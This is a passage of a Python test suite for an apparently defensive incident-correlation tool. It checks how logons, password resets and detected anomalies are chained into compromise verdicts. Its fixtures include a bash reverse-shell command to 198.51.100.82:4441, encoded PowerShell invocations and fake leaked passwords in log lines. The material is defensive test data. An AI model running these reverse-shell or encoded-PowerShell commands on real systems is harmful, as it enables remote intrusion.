             "target_typ": "host", "target_val": "hub01.example", "host": "hub01.example",
             "source": "os1 · audit", "time_kind": "point", "t0": t0, "t1": t0, "outcome": temporal.OUTCOME_EFFECT},
            {"obs_id": "H_B1", "kind": "execution", "subject_typ": "account", "subject_val": "CORP\\actor_y",
             "target_typ": "host", "target_val": "hub01.example", "host": "hub01.example",
             "source": "os2 · sysmon", "time_kind": "point", "t0": t0 + 180.0, "t1": t0 + 180.0, "outcome": temporal.OUTCOME_EFFECT},
            {"obs_id": "H_COMP", "kind": "execution", "subject_typ": "host", "subject_val": "hub01.example",
             "target_typ": "host", "target_val": "hub01.example", "host": "hub01.example",
             "source": "os3 · edr", "time_kind": "point", "t0": t0 + 3600.0, "t1": t0 + 3600.0, "outcome": temporal.OUTCOME_EFFECT},
            {"obs_id": "H_A2", "kind": "logon", "subject_typ": "account", "subject_val": "CORP\\actor_x",
             "target_typ": "host", "target_val": "hub01.example", "host": "hub01.example",
             "source": "os1 · audit", "time_kind": "point", "t0": t0 + 3700.0, "t1": t0 + 3700.0, "outcome": temporal.OUTCOME_EFFECT},
            {"obs_id": "H_B2", "kind": "execution", "subject_typ": "account", "subject_val": "CORP\\actor_y",
             "target_typ": "host", "target_val": "hub01.example", "host": "hub01.example",
             "source": "os2 · sysmon", "time_kind": "point", "t0": t0 + 3820.0, "t1": t0 + 3820.0, "outcome": temporal.OUTCOME_EFFECT},
        ]
        ctx_h = temporal.build_hop_context(obs_h, shared_infra={"host:hub01.example"})
        lk_early = {"from_obs": "H_A1", "to_obs": "H_B1", "edge_kind": "enables", "scope_kind": "host", "shared_entity": "host:hub01.example"}
        lk_after = {"from_obs": "H_A2", "to_obs": "H_B2", "edge_kind": "enables", "scope_kind": "host", "shared_entity": "host:hub01.example"}
        st_early, _ = temporal.hop_status(obs_h[0], obs_h[1], lk_early, ctx_h)
        st_after, t_after = temporal.hop_status(obs_h[3], obs_h[4], lk_after, ctx_h)
        self.assertEqual(st_early, "before", f"hub compromised only later at t0+3600 must reject earlier hop at t0: {st_early}")
        self.assertEqual(st_after, "ok", f"hub already compromised at t0+3600 must accept hop at t0+3700: {st_after}")
        self.assertAlmostEqual(t_after, t0 + 3820.0)

    def test_38_1896u_reset_then_new_device_alone_stays_unknown_or_benign_with_anomaly_and_badge(self):
        """18.96 (u): Password reset followed by logon from a NEW host/address ALONE (no linked independent
        effect from another source): NO compromise, recovery stays credible (verdict benign or Unknown with
        separating fact), the novel host/address is shown as a supporting anomaly, and Stage C badge stays."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import behaviour, workspace

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "rst_newdev"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"rst_newdev","name":"Reset New Dev"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"CORP\\\\user_u"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700375000.0
        rows = [
            (t0 - 3600.0, "ru2_pre", {
                "t": t0 - 3600.0, "sourcetype": "XmlWinEventLog:Security", "host": "wkstn01.example",
                "target_host": "wkstn01.example", "kind": "logon", "account": "CORP\\user_u",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.91", "src_ip": "198.51.100.91", "src_host": "", "os_user": "",
                "via": "Kerberos", "logon_id": "0x501", "raw": "",
            }),
            (t0 + 60.0, "ru2_rst", {
                "t": t0 + 60.0, "sourcetype": "XmlWinEventLog:Security", "host": "dc01.example",
                "target_host": "dc01.example", "kind": "account", "account": "CORP\\user_u",
                "target": "CORP", "code": "4724 0x0", "result": "success", "meaning": "password reset",
                "ip": "", "src_ip": "", "src_host": "", "os_user": "", "via": "", "logon_id": "", "raw": "",
            }),
            (t0 + 300.0, "ru2_post_new", {
                "t": t0 + 300.0, "sourcetype": "XmlWinEventLog:Security", "host": "laptop99.example",
                "target_host": "laptop99.example", "kind": "logon", "account": "CORP\\user_u",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.95", "src_ip": "198.51.100.95", "src_host": "", "os_user": "",
                "via": "NTLM", "logon_id": "0x502", "raw": "",
            }),
        ]
        blob = zlib.compress("\n".join(json.dumps([t, k, e]) for t, k, e in rows).encode("utf-8"))
        with con:
            con.execute("INSERT INTO auth_block (run, tmin, tmax, n, data) VALUES (?, ?, ?, ?, ?)",
                        ("seeds/01_u/raw/win__sec", t0 - 3600.0, t0 + 300.0, len(rows), blob))
            con.execute("INSERT INTO anom_run VALUES (?, 'app', 'log')", ("seeds/01_u/raw/app__log",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"ru2_cred", "seeds/01_u/raw/app__log", t0, "app", "log", "wkstn01.example", "leak.secret",
                 "user=CORP\\user_u password=NewDevPass99! host=wkstn01.example"),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 4, ?, ?)", ("seeds/01_u/raw/win__sec", t0 - 3600.0, t0 + 300.0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="Reset New Device Alone")
        snap = workspace.read(ed)
        # Stage C badge MUST be kept!
        self.assertTrue(
            ((snap.get("assessment") or {}).get("chains") or {}).get("post_reset_alerts"),
            "Stage C post-reset alert/badge MUST stay intact!",
        )
        beh = snap.get("behaviour") or {}
        self.assertIn(beh.get("verdict"), ("unknown", "benign"),
                      f"reset + new device alone must NOT lead as compromise: {beh}")
        ro = behaviour.read_behaviour_ro(dbp)
        ben = next(e for e in ro["explanations"] if e["kind"] == "benign")
        comp = next(e for e in ro["explanations"] if e["kind"] == "compromise")
        self.assertNotEqual(ben["verdict"], "eliminated", f"recovery must stay credible: {ben}")
        self.assertEqual(comp["observed_effects"], 0, f"novel device alone is NOT an effect: {comp}")
        # Novel host/address MUST be surfaced as a supporting anomaly!
        comp_txt = (comp["plain_summary"] + " " + comp["meta_json"]).lower()
        self.assertIn("laptop99.example", comp_txt, f"novel host must appear as supporting anomaly: {comp}")
        if beh.get("verdict") == "unknown":
            self.assertIn("separate them", str(beh.get("lead_line") or "").lower())

    def test_39_1896v_reset_new_device_plus_linked_other_source_execution_is_compromise_v67(self):
        """18.96 (v + REPORT_VERSION 67): Password reset followed by logon on a new device PLUS an
        independent execution from another source linked through an eligible Stage C hop MUST lead as
        compromise with recovery eliminated; REPORT_VERSION >= 67 rejects stored v66."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import behaviour, workspace
        from app.services import workbench as wb

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "rst_linked"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"rst_linked","name":"Reset Linked"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"CORP\\\\user_v"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700380000.0
        rows = [
            (t0 - 3600.0, "rv_pre", {
                "t": t0 - 3600.0, "sourcetype": "XmlWinEventLog:Security", "host": "wkstn01.example",
                "target_host": "wkstn01.example", "kind": "logon", "account": "CORP\\user_v",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.93", "src_ip": "198.51.100.93", "src_host": "", "os_user": "",
                "via": "Kerberos", "logon_id": "0x601", "raw": "",
            }),
            (t0 + 60.0, "rv_rst", {
                "t": t0 + 60.0, "sourcetype": "XmlWinEventLog:Security", "host": "dc01.example",
                "target_host": "dc01.example", "kind": "account", "account": "CORP\\user_v",
                "target": "CORP", "code": "4724 0x0", "result": "success", "meaning": "password reset",
                "ip": "", "src_ip": "", "src_host": "", "os_user": "", "via": "", "logon_id": "", "raw": "",
            }),
            (t0 + 300.0, "rv_post_new", {
                "t": t0 + 300.0, "sourcetype": "XmlWinEventLog:Security", "host": "app07.example",
                "target_host": "app07.example", "kind": "logon", "account": "CORP\\user_v",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.94", "src_ip": "198.51.100.94", "src_host": "", "os_user": "",
                "via": "NTLM", "logon_id": "0x602", "raw": "",
            }),
        ]
        blob = zlib.compress("\n".join(json.dumps([t, k, e]) for t, k, e in rows).encode("utf-8"))
        with con:
            con.execute("INSERT INTO auth_block (run, tmin, tmax, n, data) VALUES (?, ?, ?, ?, ?)",
                        ("seeds/01_v/raw/win__sec", t0 - 3600.0, t0 + 300.0, len(rows), blob))
            con.execute("INSERT INTO anom_run VALUES (?, 'app', 'log')", ("seeds/01_v/raw/app__log",))
            con.execute("INSERT INTO anom_run VALUES (?, 'win', 'sysmon')", ("seeds/01_v/raw/win__sysmon",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"rv_cred", "seeds/01_v/raw/app__log", t0, "app", "log", "wkstn01.example", "leak.secret",
                 "user=CORP\\user_v password=LinkedPass99! host=wkstn01.example"),
            )
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"rv_exec", "seeds/01_v/raw/win__sysmon", t0 + 420.0, "win", "sysmon", "app07.example", "win.encoded_ps",
                 'EventCode=1 User=CORP\\user_v Computer=app07.example Image=powershell.exe CommandLine="powershell -enc SQBFAFgA"'),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 4, ?, ?)", ("seeds/01_v/raw/win__sec", t0 - 3600.0, t0 + 300.0))
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_v/raw/win__sysmon", t0 + 420.0, t0 + 420.0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="Reset Linked Exec")
        snap = workspace.read(ed)
        beh = snap.get("behaviour") or {}
        self.assertEqual(beh.get("verdict"), "lead", f"linked execution after reset must lead as compromise: {beh}")
        self.assertEqual((beh.get("lead") or {}).get("kind"), "compromise")
        self.assertGreaterEqual((beh.get("lead") or {}).get("independent_sources", 0), 2)
        ro = behaviour.read_behaviour_ro(dbp)
        ben = next(e for e in ro["explanations"] if e["kind"] == "benign")
        self.assertEqual(ben["verdict"], "eliminated")

        # REPORT_VERSION >= 67 rejects stored v66
        self.assertGreaterEqual(incident.REPORT_VERSION, 67)
        tmp_v66 = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp_v66, True)
        inv_v66 = Path(tmp_v66) / "v66"
        ed_v66 = inv_v66 / "entities"
        ed_v66.mkdir(parents=True)
        published.path(ed_v66, "incident_report.html").write_text(
            '<!doctype html><meta name="voyager-report" content="66"><title>Old</title>' + (" " * 600) + "</html>",
            encoding="utf-8",
        )
        self.assertFalse(wb._report_is_valid_current(inv_v66, incident.REPORT_VERSION))

    def test_40_1897w_non_time_respecting_recurring_bridge_does_not_merge_chains(self):
        """18.97 (w): A at 20 -> B recurring at (0, 50) -> C at 30: A->B arrives at 50, B->C is only valid
        from 0, so NO time-respecting path A->B->C exists. A and C MUST NOT merge (2 chains, 1 source each).
        Tested both on the exact same-clock (0, 20, 30, 50) topology and through real incident.prepare -> workspace.save/read."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import behaviour, temporal, workspace

        # Part 1: Exact same-clock topology A(20) -> B(0, 50) -> C(30) with clock_skew_s = 0.0
        tmp_sc = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp_sc, True)
        ed_sc = Path(tmp_sc) / "entities"
        ed_sc.mkdir(parents=True)
        sqlite3.connect(ed_sc / "mapper.db").close()
        t_base = 1700390000.0
        obs_sc = [
            {"obs_id": "W_A", "kind": "execution", "subject_typ": "host", "subject_val": "app01.example",
             "target_typ": "host", "target_val": "app01.example", "host": "app01.example",
             "source": "os1 · audit", "time_kind": "point", "t0": t_base + 20.0, "t1": t_base + 20.0,
             "clock_skew_s": 0.0, "proof_refs": ["hit:wa"], "outcome": temporal.OUTCOME_EFFECT, "summary": "exec A"},
            {"obs_id": "W_B", "kind": "logon", "subject_typ": "account", "subject_val": "CORP\\actor_w",
             "target_typ": "host", "target_val": "app01.example", "host": "app01.example",
             "source": "win · sec", "time_kind": "recurring", "t0": t_base + 0.0, "t1": t_base + 50.0,
             "occurrences": [(t_base + 0.0, t_base + 0.0, 1), (t_base + 50.0, t_base + 50.0, 1)],
             "clock_skew_s": 0.0, "proof_refs": ["auth:wb"], "outcome": temporal.OUTCOME_EFFECT, "summary": "logon B"},
            {"obs_id": "W_C", "kind": "execution", "subject_typ": "account", "subject_val": "CORP\\actor_w",
             "target_typ": "host", "target_val": "app02.example", "host": "app02.example",
             "source": "os2 · sysmon", "time_kind": "point", "t0": t_base + 30.0, "t1": t_base + 30.0,
             "clock_skew_s": 0.0, "proof_refs": ["hit:wc"], "outcome": temporal.OUTCOME_EFFECT, "summary": "exec C"},
        ]
        links_sc = [
            {"link_id": "L_AB", "from_obs": "W_A", "to_obs": "W_B", "edge_kind": "enables",
             "scope_kind": "host", "shared_entity": "host:app01.example", "reason": "host pivot", "t0": t_base + 50.0},
            {"link_id": "L_BC", "from_obs": "W_B", "to_obs": "W_C", "edge_kind": "precedes",
             "scope_kind": "credential", "shared_entity": "account:corp\\actor_w", "reason": "account follow-on", "t0": t_base + 30.0},
        ]
        ev_sc = temporal.build_temporal_model("W_A", obs_sc, links_sc)
        out_sc = behaviour.build_behaviour_and_hypotheses(ed_sc, {}, {"steps": [], "context": [], "creds": []}, ev_sc, {})
        self.assertEqual((out_sc.get("lead") or {}).get("independent_sources"), 1,
                         f"non-time-respecting A(20)->B(0,50)->C(30) must NOT merge into 2 sources: {out_sc}")
        self.assertFalse(str((out_sc.get("lead") or {}).get("title") or "").lower().startswith("confirmed"))
        self.assertEqual(len(out_sc.get("unrelated") or []), 1,
                         f"A and C must form 2 separate chains (1 lead + 1 unrelated): {out_sc}")
        self.assertEqual(out_sc["unrelated"][0]["independent_sources"], 1)

        # Part 2: Full production path incident.prepare -> workspace.save/read
        # Scaled 10x (0, 200, 300, 500) so cross-source gaps clear ±60s skew and ONLY time ordering separates (w) from (x)
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "w_prod"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"w_prod","name":"W Prod"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"app01.example"},{"value":"CORP\\\\actor_w"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700395000.0
        rows_b = [
            (t0 + 0.0, "wb_0", {
                "t": t0 + 0.0, "sourcetype": "XmlWinEventLog:Security", "host": "app01.example",
                "target_host": "app01.example", "kind": "logon", "account": "CORP\\actor_w",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.81", "src_ip": "198.51.100.81", "src_host": "", "os_user": "",
                "via": "Kerberos", "logon_id": "", "raw": "",
            }),
            (t0 + 500.0, "wb_50", {
                "t": t0 + 500.0, "sourcetype": "XmlWinEventLog:Security", "host": "app01.example",
                "target_host": "app01.example", "kind": "logon", "account": "CORP\\actor_w",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.81", "src_ip": "198.51.100.81", "src_host": "", "os_user": "",
                "via": "Kerberos", "logon_id": "", "raw": "",
            }),
        ]
        blob_b = zlib.compress("\n".join(json.dumps([t, k, e]) for t, k, e in rows_b).encode("utf-8"))
        with con:
            con.execute("INSERT INTO auth_block (run, tmin, tmax, n, data) VALUES (?, ?, ?, ?, ?)",
                        ("seeds/01_w/raw/win__sec", t0, t0 + 500.0, len(rows_b), blob_b))
            con.execute("INSERT INTO anom_run VALUES (?, 'os1', 'audit')", ("seeds/01_w/raw/os1__audit",))
            con.execute("INSERT INTO anom_run VALUES (?, 'os2', 'sysmon')", ("seeds/01_w/raw/os2__sysmon",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"wa_1", "seeds/01_w/raw/os1__audit", t0 + 200.0, "os1", "audit", "app01.example", "unix.revshell",
                 f'type=EXECVE msg=audit({t0 + 200.0}:1): argc=3 a0="bash" a1="-i" a2=">& /dev/tcp/198.51.100.82/4441 0>&1"'),
            )
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"wc_1", "seeds/01_w/raw/os2__sysmon", t0 + 300.0, "os2", "sysmon", "app02.example", "win.encoded_ps",
                 'EventCode=1 User=CORP\\actor_w Computer=app02.example Image=powershell.exe CommandLine="powershell -enc SQBFAFgA"'),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 2, ?, ?)", ("seeds/01_w/raw/win__sec", t0, t0 + 500.0))
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_w/raw/os1__audit", t0 + 200.0, t0 + 200.0))
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_w/raw/os2__sysmon", t0 + 300.0, t0 + 300.0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="W Prod")
        snap = workspace.read(ed)
        beh = snap.get("behaviour") or {}
        lead = beh.get("lead") or {}
        self.assertEqual(lead.get("independent_sources"), 1,
                         f"(w) prod A(200)->B(0,500)->C(300) must NOT merge: {beh}")
        self.assertFalse(str(lead.get("title") or "").lower().startswith("confirmed"))
        unrelated = beh.get("unrelated") or []
        self.assertEqual(len(unrelated), 1, f"(w) must yield 2 chains (lead + 1 unrelated): {beh}")
        self.assertEqual(unrelated[0].get("independent_sources"), 1)

    def test_41_1897x_time_respecting_recurring_control_merges_and_propagates_arrival_time(self):
        """18.97 (x): Control — exact same setup as (w) with C at 60 (600s in prod) instead of 30 (300s).
        Time-respecting path A(20)->B(50)->C(60) exists: MUST merge into 1 Confirmed chain with 2 sources,
        and propagated arrival time on real accepted Stage C hops MUST be non-None (`t0` key, never `None`)."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import behaviour, temporal, workspace

        # Part 1: Exact same-clock control A(20) -> B(0, 50) -> C(60)
        tmp_sc = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp_sc, True)
        ed_sc = Path(tmp_sc) / "entities"
        ed_sc.mkdir(parents=True)
        sqlite3.connect(ed_sc / "mapper.db").close()
        t_base = 1700390000.0
        obs_sc = [
            {"obs_id": "X_A", "kind": "execution", "subject_typ": "host", "subject_val": "app01.example",
             "target_typ": "host", "target_val": "app01.example", "host": "app01.example",
             "source": "os1 · audit", "time_kind": "point", "t0": t_base + 20.0, "t1": t_base + 20.0,
             "clock_skew_s": 0.0, "proof_refs": ["hit:xa"], "outcome": temporal.OUTCOME_EFFECT, "summary": "exec A"},
            {"obs_id": "X_B", "kind": "logon", "subject_typ": "account", "subject_val": "CORP\\actor_x",
             "target_typ": "host", "target_val": "app01.example", "host": "app01.example",
             "source": "win · sec", "time_kind": "recurring", "t0": t_base + 0.0, "t1": t_base + 50.0,
             "occurrences": [(t_base + 0.0, t_base + 0.0, 1), (t_base + 50.0, t_base + 50.0, 1)],
             "clock_skew_s": 0.0, "proof_refs": ["auth:xb"], "outcome": temporal.OUTCOME_EFFECT, "summary": "logon B"},
            {"obs_id": "X_C", "kind": "execution", "subject_typ": "account", "subject_val": "CORP\\actor_x",
             "target_typ": "host", "target_val": "app02.example", "host": "app02.example",
             "source": "os2 · sysmon", "time_kind": "point", "t0": t_base + 60.0, "t1": t_base + 60.0,
             "clock_skew_s": 0.0, "proof_refs": ["hit:xc"], "outcome": temporal.OUTCOME_EFFECT, "summary": "exec C"},
        ]
        links_sc = [
            {"link_id": "L_AB", "from_obs": "X_A", "to_obs": "X_B", "edge_kind": "enables",
             "scope_kind": "host", "shared_entity": "host:app01.example", "reason": "host pivot", "t0": t_base + 50.0},
            {"link_id": "L_BC", "from_obs": "X_B", "to_obs": "X_C", "edge_kind": "precedes",
             "scope_kind": "credential", "shared_entity": "account:corp\\actor_x", "reason": "account follow-on", "t0": t_base + 60.0},
        ]
        ev_sc = temporal.build_temporal_model("X_A", obs_sc, links_sc)
        # Assert Stage C writes `t0` (non-None) on real accepted hops, and behaviour propagates it cleanly!
        c_hops = ((ev_sc.get("inference") or {}).get("hypotheses") or {}).get("X_C", {}).get("hops") or []
        self.assertEqual(len(c_hops), 2, f"expected 2 accepted hops A->B->C: {c_hops}")
        self.assertIsNotNone(c_hops[0].get("t0"), f"real accepted hop must carry non-None t0: {c_hops[0]}")
        self.assertAlmostEqual(c_hops[0]["t0"], t_base + 50.0)
        self.assertAlmostEqual(c_hops[1]["t0"], t_base + 60.0)
        out_sc = behaviour.build_behaviour_and_hypotheses(ed_sc, {}, {"steps": [], "context": [], "creds": []}, ev_sc, {})
        self.assertEqual((out_sc.get("lead") or {}).get("independent_sources"), 2,
                         f"time-respecting A(20)->B(50)->C(60) must merge into 2 sources: {out_sc}")
        self.assertTrue(str((out_sc.get("lead") or {}).get("title") or "").lower().startswith("confirmed"))
        self.assertEqual(out_sc.get("unrelated") or [], [])
        # Also verify non-None propagated arrival time recorded by behaviour's accepted-path verifier
        prop_arr = out_sc.get("accepted_hop_arrivals") or {}
        self.assertTrue(prop_arr and all(v is not None for v in prop_arr.values()),
                        f"propagated arrival times on accepted hops must be non-None: {prop_arr}")
        self.assertAlmostEqual(prop_arr.get(("X_B", "X_C")), t_base + 60.0)

        # Part 2: Full production path incident.prepare -> workspace.save/read with C at t0 + 600
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "x_prod"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"x_prod","name":"X Prod"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"app01.example"},{"value":"CORP\\\\actor_x"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700400000.0
        rows_b = [
            (t0 + 0.0, "xb_0", {
                "t": t0 + 0.0, "sourcetype": "XmlWinEventLog:Security", "host": "app01.example",
                "target_host": "app01.example", "kind": "logon", "account": "CORP\\actor_x",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.81", "src_ip": "198.51.100.81", "src_host": "", "os_user": "",
                "via": "Kerberos", "logon_id": "", "raw": "",
            }),
            (t0 + 500.0, "xb_50", {
                "t": t0 + 500.0, "sourcetype": "XmlWinEventLog:Security", "host": "app01.example",
                "target_host": "app01.example", "kind": "logon", "account": "CORP\\actor_x",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.81", "src_ip": "198.51.100.81", "src_host": "", "os_user": "",
                "via": "Kerberos", "logon_id": "", "raw": "",
            }),
        ]
        blob_b = zlib.compress("\n".join(json.dumps([t, k, e]) for t, k, e in rows_b).encode("utf-8"))
        with con:
            con.execute("INSERT INTO auth_block (run, tmin, tmax, n, data) VALUES (?, ?, ?, ?, ?)",
                        ("seeds/01_x/raw/win__sec", t0, t0 + 500.0, len(rows_b), blob_b))
            con.execute("INSERT INTO anom_run VALUES (?, 'os1', 'audit')", ("seeds/01_x/raw/os1__audit",))
            con.execute("INSERT INTO anom_run VALUES (?, 'os2', 'sysmon')", ("seeds/01_x/raw/os2__sysmon",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"xa_1", "seeds/01_x/raw/os1__audit", t0 + 200.0, "os1", "audit", "app01.example", "unix.revshell",
                 f'type=EXECVE msg=audit({t0 + 200.0}:1): argc=3 a0="bash" a1="-i" a2=">& /dev/tcp/198.51.100.82/4441 0>&1"'),
            )
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"xc_1", "seeds/01_x/raw/os2__sysmon", t0 + 600.0, "os2", "sysmon", "app02.example", "win.encoded_ps",
                 'EventCode=1 User=CORP\\actor_x Computer=app02.example Image=powershell.exe CommandLine="powershell -enc SQBFAFgA"'),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 2, ?, ?)", ("seeds/01_x/raw/win__sec", t0, t0 + 500.0))
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_x/raw/os1__audit", t0 + 200.0, t0 + 200.0))
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_x/raw/os2__sysmon", t0 + 600.0, t0 + 600.0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="X Prod")
        snap = workspace.read(ed)
        beh = snap.get("behaviour") or {}
        lead = beh.get("lead") or {}
        self.assertEqual(lead.get("independent_sources"), 2,
                         f"(x) prod A(200)->B(500)->C(600) MUST merge into 2 sources: {beh}")
        self.assertEqual(lead.get("confidence"), "strong")
        self.assertTrue(str(lead.get("title") or "").lower().startswith("confirmed"))
        self.assertEqual(beh.get("unrelated") or [], [])
        # Confirm real persisted ev_hypothesis hops carry non-None t0
        ro_ev = temporal.read_evidence_ro(dbp)
        hyps_map = ro_ev.get("hypotheses") or {}
        real_hops = [
            h
            for hp in (hyps_map.values() if isinstance(hyps_map, dict) else hyps_map)
            for h in (hp.get("hops") or json.loads(hp.get("hops_json") or "[]"))
            if not h.get("anchor_entry")
        ]
        self.assertTrue(real_hops and all(h.get("t0") is not None for h in real_hops),
                        f"all real accepted ev_hypothesis hops must have non-None t0: {real_hops}")

    def test_42_1897y_pre_reset_effect_on_earlier_occurrence_does_not_eliminate_recovery(self):
        """18.97 (y): Recurring logon observation B has an earlier pre-reset occurrence (t0-3600) linked
        to a pre-reset effect from another source (t0-3000), a password reset at t0+60, and a post-reset
        use at used_at=t0+300 with NO post-reset effect. Recovery MUST NOT be eliminated (unknown/benign,
        Stage C badge kept), and the post-reset logon must NOT merge with the pre-reset effect into 2 sources."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import behaviour, workspace

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "y_prereset"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"y_prereset","name":"Y PreReset"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"CORP\\\\user_y"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700405000.0
        # Recurring AUTH on app07.example (logon_id="" -> single recurring obs with occurrences t0-3600 and t0+300)
        rows = [
            (t0 - 3600.0, "ry_pre", {
                "t": t0 - 3600.0, "sourcetype": "XmlWinEventLog:Security", "host": "app07.example",
                "target_host": "app07.example", "kind": "logon", "account": "CORP\\user_y",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.96", "src_ip": "198.51.100.96", "src_host": "", "os_user": "",
                "via": "Kerberos", "logon_id": "", "raw": "",
            }),
            (t0 + 60.0, "ry_rst", {
                "t": t0 + 60.0, "sourcetype": "XmlWinEventLog:Security", "host": "dc01.example",
                "target_host": "dc01.example", "kind": "account", "account": "CORP\\user_y",
                "target": "CORP", "code": "4724 0x0", "result": "success", "meaning": "password reset",
                "ip": "", "src_ip": "", "src_host": "", "os_user": "", "via": "", "logon_id": "", "raw": "",
            }),
            (t0 + 300.0, "ry_post", {
                "t": t0 + 300.0, "sourcetype": "XmlWinEventLog:Security", "host": "app07.example",
                "target_host": "app07.example", "kind": "logon", "account": "CORP\\user_y",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.96", "src_ip": "198.51.100.96", "src_host": "", "os_user": "",
                "via": "Kerberos", "logon_id": "", "raw": "",
            }),
        ]
        blob = zlib.compress("\n".join(json.dumps([t, k, e]) for t, k, e in rows).encode("utf-8"))
        with con:
            con.execute("INSERT INTO auth_block (run, tmin, tmax, n, data) VALUES (?, ?, ?, ?, ?)",
                        ("seeds/01_y/raw/win__sec", t0 - 3600.0, t0 + 300.0, len(rows), blob))
